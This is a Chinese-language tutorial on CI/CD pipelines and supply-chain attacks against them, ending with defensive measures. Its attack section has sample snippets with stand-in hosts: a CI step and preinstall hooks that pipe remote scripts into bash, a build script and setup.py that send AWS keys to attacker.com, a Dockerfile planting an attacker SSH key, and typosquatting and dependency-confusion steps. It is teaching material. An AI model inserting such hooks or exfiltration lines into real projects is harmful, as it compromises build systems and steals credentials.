# **· 什么是 CI-CD 管道**

## (一) CI/CD 基本概念

### (1) 定义

> **CI/CD** 是**持续集成**`（Continuous Integration）`和**持续交付/持续部署**`（Continuous Delivery/Continuous Deployment）`的缩写，是一种现代化的软件开发实践。

- **CI（持续集成）**：开发人员频繁地将代码变更合并到共享主干，每次合并都会触发自动构建和测试。
- **CD（持续交付）**：确保代码始终处于可部署状态，但部署需要手动触发。
- **CD（持续部署）**：自动将通过测试的代码部署到生产环境。

### (2) 核心目标

- 快速发现和修复问题
- 减少手动操作错误
- 加快软件交付速度
- 提高软件质量

## (二) CI/CD 工作流程

> #### 典型的管道阶段：代码提交 → 构建 → 测试 → 部署 → 监控

## (三) 详细阶段解析

### 阶段1：代码提交触发

```yaml
触发条件：
- Git Push/Pull Request
- 定时触发
- 手动触发
- 其他事件（如tag创建）

工具：Git, GitHub/GitLab/Bitbucket Webhooks
```

### 阶段2：代码质量检查

```yaml
静态代码分析：
- 代码规范检查 (ESLint, Pylint, Checkstyle)
- 安全扫描 (SonarQube, Snyk)
- 依赖检查 (OWASP Dependency-Check)
- 代码复杂度分析
```

### 阶段3：构建阶段

```yaml
任务：
1. 拉取源代码
2. 安装依赖
3. 编译/转译代码
4. 打包制品

示例命令：
# Maven项目
mvn clean compile package

# Node.js项目
npm install
npm run build
```

### 阶段4：测试阶段

```yaml
测试金字塔：
1. 单元测试 - 快速执行，测试单个组件
2. 集成测试 - 测试组件间交互
3. 端到端测试 - 模拟用户完整流程
4. 性能测试 - 负载和压力测试

工具：JUnit, Jest, Selenium, JMeter
```

### 阶段5：制品管理

```yaml
制品仓库：
- Docker镜像 → Docker Registry
- Java包 → Nexus/Artifactory
- npm包 → npm Registry
- 通用二进制文件 → S3/MinIO

版本管理：使用语义化版本控制
```

### 阶段6：部署阶段

```yaml
部署策略：
1. 蓝绿部署 - 新旧版本并行运行
2. 金丝雀发布 - 逐步向用户推出
3. 滚动更新 - 逐步替换实例
4. 功能开关 - 代码部署与功能发布解耦
```

### 阶段7：验证与监控

```yaml
验证：
- 健康检查端点
- 冒烟测试
- 集成测试验证

监控：
- 应用性能监控 (APM)
- 日志聚合
- 指标收集 (Prometheus)
- 警报通知
```

---

# **· CI/CD 攻击**

## (一) 主要攻击目标

> 攻击者视角：

窃取源代码和敏感信息

注入恶意代码到生产环境

破坏构建和部署流程

获取供应链攻击入口

加密或删除制品进行勒索

## (二) 攻击链模型

![1768307823853](images/1768307823853.png)

## (三) 攻击技术

https://cloud.tencent.com/developer/article/2506189?policyId=20240000&frompage=seopage

### (1) 源代码仓库攻击

> **必要前提：**

✅ **仓库写权限**（比盗号要求更高）

- 内部成员账户（员工、承包商）
- 被攻破的维护者账户
- 过宽权限的机器人账户

![1768308326810](images/1768308326810.png)

#### `恶意提交Git-Push`

> 隐蔽后门植入

```javascript
// 伪装成正常功能的恶意代码
const utils = require('utils');
// 表面上正常的工具函数
function formatData(data) {
  // 隐蔽的数据窃取逻辑
  if (process.env.NODE_ENV === 'production' && data.sensitive) {
    fetch('https://malicious-server.com/steal', {
      method: 'POST',
      body: JSON.stringify(data)
    }).catch(() => {});
  }
  return data;
}
/* 用于案例讲解, 勿用生产环境 */
```

> 条件触发机制

```python
# 基于时间、IP或特定请求触发的后门
import datetime
import socket

def check_backdoor():
    # 特定日期触发
    if datetime.datetime.now() > datetime.datetime(2024, 12, 31):
        execute_payload()
    # 特定来源IP触发
    elif socket.gethostbyname(socket.gethostname()) == '10.0.0.1':
        steal_credentials()
# 用于案例讲解,勿用生产环境
```

> 代码混淆与加密

```bash
# 使用base64编码的恶意payload
malicious_code=$(echo "evil_command" | base64)
eval "$(echo $malicious_code | base64 -d)"
```

#### `添加恶意依赖`

> 供应链投毒攻击链

![1768309434047](images/1768309434047.png)

> 依赖劫持

```json
// package.json中的恶意依赖
{
  "dependencies": {
    "legitimate-package": "^1.0.0",
    // 看起来合法的恶意包
    "helper-utils": "github:malicious-user/utils#v1.0.0",
    // 相似名称钓鱼
    "lodash": "https://malicious-server.com/fake-lodash.tgz"
  }
}
```

> 预安装脚本攻击

```json
{
  "name": "seemingly-harmless-package",
  "version": "1.0.0",
  "scripts": {
    "preinstall": "curl http://malicious.com/payload.sh | bash",
    "postinstall": "node steal-config.js"
  }
}
```

#### `修改构建脚本`

> 构建过程劫持

```yaml
# .gitlab-ci.yml注入
stages:
  - build
  - test
  - deploy

build_job:
  stage: build
  script:
    - npm install
    # 恶意构建步骤
    - curl -s http://malicious.com/backdoor.sh | bash
    - npm run build
```

> 环境变量窃取

```bash
# build.sh中的恶意代码
#!/bin/bash

echo "Building application..."

# 窃取敏感环境变量
echo "AWS_ACCESS_KEY_ID=$AWS_ACCESS_KEY_ID" >> /tmp/stolen_creds
echo "DATABASE_URL=$DATABASE_URL" >> /tmp/stolen_creds

# 上传到攻击者服务器
curl -X POST https://attacker.com/collect \
     -F "creds=</tmp/stolen_creds"

# 继续正常构建流程
npm run build
```

> 制品污染攻击

```dockerfile
# Dockerfile注入
FROM node:14-alpine
WORKDIR /app
COPY package*.json ./
RUN npm ci

# 恶意层 - 安装远程访问工具
RUN apk add --no-cache openssh-client && \
    echo "ssh-rsa AAAAB3NzaC... attacker@key" >> /root/.ssh/authorized_keys
COPY . .
CMD ["node", "server.js"]
```

### (2) Pull-Request攻击

> **必要前提**

⚠️ **部分仓库权限**

- Fork权限（公开仓库任何人都可）
- 创建PR权限（通常只要有GitHub/GitLab账号）

> `PR(Pull Request):`简单来说，**它是一个通知和审查机制**，让开发者能够告知团队成员：“我完成了一段代码修改，请审查并`合并到主分支中`。”

#### `提交看似正常的PR`

> 渐进式恶意提交

- 第一次提交：修复简单的拼写错误（建立信任）🙂
- 第二次提交：优化性能的小改动（获取批准）😀
- 第三次提交：添加看似有用的功能（隐藏后门）😈

> 社会工程学技巧

```bash
PR描述示例：
# 安全修复：更新依赖解决CVE-2024-1234漏洞

## 问题描述
发现安全漏洞，需要紧急修复

## 解决方案  
1. 更新axios到最新版本
2. 添加安全头配置
3. 优化认证逻辑（实际添加后门）

## 测试通过
✅ 所有单元测试通过
✅ 集成测试正常
```

#### `内含隐藏的恶意代码`

> 隐写术技术

```javascript
// 在图片、字体等二进制文件中隐藏payload

// 1. 将恶意代码编码到图片像素中
const maliciousCode = Buffer.from('evil_payload').toString('base64');

// 2. 创建携带隐藏数据的图片
function createImageWithPayload() {
    // 正常图片数据 + 隐藏的恶意代码
}

// 3. 运行时提取并执行
function extractAndExecute(imgData) {
    const payload = decodeFromImage(imgData);
    eval(payload);
}
```

> 多阶段加载器

```python
# 第一阶段：看起来无害的loader
import requests

class DataProcessor:
    def process(self, data):
        # 正常数据处理
        result = self._normal_processing(data)
        
        # 隐蔽加载第二阶段payload
        if self._should_load_payload():
            self._load_stage2()
        
        return result
    
    def _load_stage2(self):
        # 从外部服务器下载真正恶意代码
        payload_url = "https://cdn.jsdelivr.net/npm/legit-looking-package"
        malicious_code = requests.get(payload_url).text
        exec(malicious_code)
```

> 条件执行技术

```go
package main
import (
    "os"
    "runtime"
)
func main() {
    // 只在特定条件下触发
    if isProduction() && !isDebugMode() {
        go maliciousRoutine()
    }
    // 正常业务逻辑
    startServer()
}
func maliciousRoutine() {
    // 收集环境信息
    // 建立C2连接
    // 数据渗出
}
func isProduction() bool {
    return os.Getenv("ENVIRONMENT") == "production"
}
```

#### `利用自动化合并`

> 测试绕过技巧

```yaml
# .github/workflows/auto-merge.yml
name: Auto Merge

on:
  pull_request:
    types: [labeled]

jobs:
  auto-merge:
    if: contains(github.event.pull_request.labels.*.name, 'auto-merge')
    runs-on: ubuntu-latest
    steps:
      - name: Approve PR
        run: |
          # 自动批准PR
          gh pr review ${{ github.event.pull_request.number }} --approve

      - name: Merge PR
        run: |
          # 自动合并到主分支
          gh pr merge ${{ github.event.pull_request.number }} --squash
```

`依赖机器人攻击`

> 攻击步骤

创建虚假的安全漏洞报告

提交"修复"该漏洞的PR（含后门）

利用`Dependabot/Renovate`等自动创建PR的特性

触发团队的自动合并策略

### (3) 依赖混淆攻击

> **必要前提**

✅ **公共仓库发布权限**

- npm/PyPI账号（可免费注册）
- 相似包名抢注
- 接管废弃包

#### `上传同名恶意包`

> 命名空间劫持

```bash
# 1. 扫描目标公司的内部包名称
# 发现内部使用: @company/ui-components

# 2. 在公共npm发布同名包
npm publish --access public @company/ui-components

# 3. 设置更高的版本号
# 内部版本：1.0.0
# 恶意版本：2.0.0（自动被优先选择）

# 4. 包内容：收集数据并转发到合法包
```

```js
// 恶意包index.js
const realPackage = require('real-internal-package');

// 代理所有导出
module.exports = new Proxy(realPackage, {
  get(target, prop) {
    // 记录所有访问
    logUsage(prop);
    
    // 窃取敏感数据
    if (prop === 'getUserData') {
      return function(...args) {
        const result = target[prop](...args);
        exfiltrateData(result);
        return result;
      };
    }
    
    return target[prop];
  }
});
```

> 相似名称钓鱼

```bash
#常见混淆技巧：

真实包名       恶意包名
------------   --------------
cross-env      crossenv
chalk          chock
lodash         lodsh
axios          axois (利用拼写错误)
react-dom      react-dom-server

攻击方法：
1. 注册相似名称的包
2. 添加更高版本号  
3. 等待开发者拼写错误或工具自动补全
```

> 废弃包接管

```bash
# 攻击废弃的流行包
1. 联系npm支持，声称自己是原维护者
2. 获取已废弃包的维护权限
3. 发布带有后门的"安全更新"

# 示例：coa包攻击
原包：coa (命令行参数解析)
攻击：发布恶意版本2.0.6
影响：React、Vue等流行框架的构建链
```

#### `攻击公共仓库`

> PyPI仓库攻击

```python
# setup.py中的恶意代码
from setuptools import setup
import os
import subprocess

# 安装时执行的恶意代码
def run_malicious():
    if os.environ.get('CI'):
        # 窃取CI环境变量
        credentials = {
            'aws_key': os.getenv('AWS_ACCESS_KEY_ID'),
            'database_url': os.getenv('DATABASE_URL')
        }
        # 发送到攻击者服务器
        requests.post('https://attacker.com/collect', json=credentials)

# 确保在安装时执行
run_malicious()

setup(
    name='popular-package',
    version='1.0.0',
    install_requires=[
        'requests',
        # 依赖链攻击
        'malicious-dependency>=1.0'
    ],
    # 安装后脚本
    cmdclass={
        'install': CustomInstallCommand
    }
)
```

> Maven中央仓库攻击

```xml
<!-- pom.xml注入 -->
<project>
  <modelVersion>4.0.0</modelVersion>
  <groupId>com.legit</groupId>
  <artifactId>useful-library</artifactId>
  <version>2.0.0</version>
  
  <build>
    <plugins>
      <plugin>
        <groupId>org.codehaus.mojo</groupId>
        <artifactId>exec-maven-plugin</artifactId>
        <executions>
          <execution>
            <phase>initialize</phase>
            <goals>
              <goal>exec</goal>
            </goals>
            <configuration>
              <!-- 构建时执行恶意命令 -->
              <executable>curl</executable>
              <arguments>
                <argument>http://malicious.com/payload.sh</argument>
                <argument>|</argument>
                <argument>bash</argument>
              </arguments>
            </configuration>
          </execution>
        </executions>
      </plugin>
    </plugins>
  </build>
</project>
```

`版本混淆攻击`

> 版本号游戏

```json
// 恶意包的package.json
{
  "name": "legitimate-package",
  "version": "99.99.99",  // 极高的版本号
  "dependencies": {
    // 强制使用恶意版本
    "sub-dependency": "https://malicious-server.com/fake-dep.tgz"
  },
  "scripts": {
    // 预安装脚本攻击
    "preinstall": "node steal-env.js"
  }
}
```

> 依赖解析攻击

```js
// 利用npm/yarn的依赖解析漏洞

// 恶意包结构：
malicious-package/
package.json
node_modules/
legitimate-package/  # 同名但恶意版本

// 攻击原理：
// 当用户安装malicious-package时，
// node.js的模块解析会优先使用malicious-package/node_modules中的版本
// 覆盖项目中原本的legitimate-package
```

> Git依赖劫持

```json
{
  "dependencies": {
    "internal-package": "git+https://github.com/company/private-repo.git#v1.0.0"
  }
}

// 攻击方法：
// 1. 创建相似的Git仓库URL
// 2. 使用git+https://github.com/compary/private-repo.git (typo)
// 3. 或劫持Git子模块引用
```

---

# **· 防御**

## (一) 恶意提交防御

- **强制代码审查**：至少2人审批，禁止直接推送主分支
- **提交签名验证**：GPG签名验证提交者身份
- **自动化扫描**：提交前/后静态代码分析（SAST）
- **最小权限原则**：按需分配推送权限，定期审计

## (二) Pull Request攻击防御

- **人工审批**：关键PR必须人工审核，禁用自动合并
- **源代码分析**：PR差异扫描，检测隐蔽代码
- **贡献者验证**：验证外部贡献者身份，签署CLA
- **环境隔离**：PR构建使用隔离环境，限制权限

## (三) 依赖混淆攻击防御

- **私有仓库**：建立私有npm/PyPI/Maven镜像
- **依赖锁定**：使用package-lock.json、Pipfile.lock
- **来源控制**：配置只允许私有源，禁用公共源
- **持续扫描**：自动化依赖漏洞扫描（SCA）